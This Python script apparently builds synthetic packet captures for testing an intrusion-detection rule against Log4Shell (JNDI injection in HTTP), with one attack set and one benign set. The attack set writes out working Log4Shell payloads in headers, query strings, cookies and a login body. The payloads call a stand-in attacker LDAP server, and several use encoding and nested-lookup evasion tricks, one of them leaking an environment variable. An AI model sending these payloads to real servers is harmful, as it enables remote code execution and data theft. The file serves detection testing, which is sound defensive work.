#!/usr/bin/env python3
"""Crafted (synthetic) traces for rule 230 (Log4Shell JNDI in HTTP).
Usage: gen.py <attack.pcap> <benign.pcap>
Provenance: crafted with scapy, one TCP flow per request (handshake, request, ACK, 200 OK);
timing is not real (the rule is a single-packet signature, so it does not depend on it).
Addresses are RFC 5737 TEST-NET / 10.0.0.0/8 stand-ins; no real host is named."""
import sys
from scapy.all import Ether, IP, TCP, Raw, wrpcap

C, S = "10.0.0.1", "10.0.0.2"
Ec = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02")
Es = Ether(src="02:00:00:00:00:02", dst="02:00:00:00:00:01")
ATK = "203.0.113.9:1389"      # stand-in attacker LDAP server (TEST-NET-3)


def flow(sport, req, dport=8080):
    resp = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nContent-Type: text/plain\r\n\r\nok"
    n, m = len(req), len(resp)
    return [
        Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="S", seq=100),
        Es/IP(src=S, dst=C)/TCP(sport=dport, dport=sport, flags="SA", seq=500, ack=101),
        Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="A", seq=101, ack=501),
        Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="PA", seq=101, ack=501)/Raw(req),
        Es/IP(src=S, dst=C)/TCP(sport=dport, dport=sport, flags="A", seq=501, ack=101 + n),
        Es/IP(src=S, dst=C)/TCP(sport=dport, dport=sport, flags="PA", seq=501, ack=101 + n)/Raw(resp),
        Ec/IP(src=C, dst=S)/TCP(sport=sport, dport=dport, flags="FA", seq=101 + n, ack=501 + m),
    ]


def get(uri="/", **hdr):
    h = {"Host": "app.example.test", "User-Agent": "curl/7.74.0", "Accept": "*/*"}
    h.update(hdr)
    return ("GET %s HTTP/1.1\r\n" % uri + "".join("%s: %s\r\n" % kv for kv in h.items()) + "\r\n").encode()


def post(body, **hdr):
    h = {"Host": "app.example.test", "User-Agent": "curl/7.74.0", "Content-Type": "application/x-www-form-urlencoded",
         "Content-Length": str(len(body))}
    h.update(hdr)
    return ("POST /login HTTP/1.1\r\n" + "".join("%s: %s\r\n" % kv for kv in h.items()) + "\r\n" + body).encode()


attacks = [
    ("V1 plain in custom header", get(**{"X-Api-Version": "${jndi:ldap://%s/a}" % ATK})),
    ("V1 plain in User-Agent, rmi", get(**{"User-Agent": "${jndi:rmi://%s/a}" % ATK})),
    ("V1 plain in URI query", get("/search?q=${jndi:ldap://%s/a}" % ATK)),
    ("V2 url-encoded in URI", get("/search?q=%24%7Bjndi%3Aldap%3A%2F%2F" + ATK.replace(":", "%3A") + "%2Fa%7D")),
    ("V2 double url-encoded", get("/s?q=%2524%257Bjndi%253Aldap%253A%252F%252F" + ATK.replace(":", "%253A") + "%252Fa%257D")),
    ("V5 dns scheme in Referer", get(Referer="${jndi:dns://%s/a}" % ATK)),
    ("V5 ldaps scheme in Cookie", get(Cookie="session=${jndi:ldaps://%s/a}" % ATK)),
    ("V1 in POST body", post("user=${jndi:ldap://%s/a}&pw=x" % ATK)),
    ("V4 lower lookups in X-Forwarded-For", get(**{"X-Forwarded-For": "${${lower:j}ndi:${lower:l}dap://%s/a}" % ATK})),
    ("V4 env default in Cookie", get(Cookie="${j${env:NaN:-}ndi:ldap://%s/a}" % ATK)),
    ("V4 ::- lookups, upper-case", get(**{"X-Api-Version": "${${::-J}${::-n}${::-D}${::-i}:${::-r}${::-m}${::-i}://%s/a}" % ATK})),
    ("V4 nested default", get(**{"X-Api-Version": "${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//%s/a}" % ATK})),
    ("V1 jndi with inner lookup in host part", get(**{"X-Api-Version": "${jndi:ldap://${env:USER}.%s/a}" % ATK})),
]
benign = [
    ("plain page", get("/index.html")),
    ("search with encoded braces", get("/search?q=%24%7Bname%7D")),
    ("template text in body", post("tpl=Hello ${user}, today is ${date:yyyy-MM-dd}")),
    ("word jndi without lookup", get("/docs/jndi-tutorial?topic=jndi:ldap")),
    ("ldap url text without ${jndi:", get("/redirect?to=ldap://directory.example.test/ou=people")),
    ("non-jndi lookups", get(**{"X-Api-Version": "${java:version} ${lower:ABC} ${env:HOME:-x} ${::-j}"})),
    ("jndi lookup with unknown scheme", get(**{"X-Api-Version": "${jndi:java:comp/env}"})),
    ("unterminated lookup", get(**{"X-Api-Version": "${${jndi"})),
    ("post json", post('{"a": 1, "b": "text"}', **{"Content-Type": "application/json"})),
]


def build(items, out, base):
    pk = []
    for i, (name, req) in enumerate(items):
        pk += flow(base + i, req)
    wrpcap(out, pk)
    print(out, len(items), "flows", len(pk), "frames")


build(attacks, sys.argv[1], 41000)
build(benign, sys.argv[2], 42000)
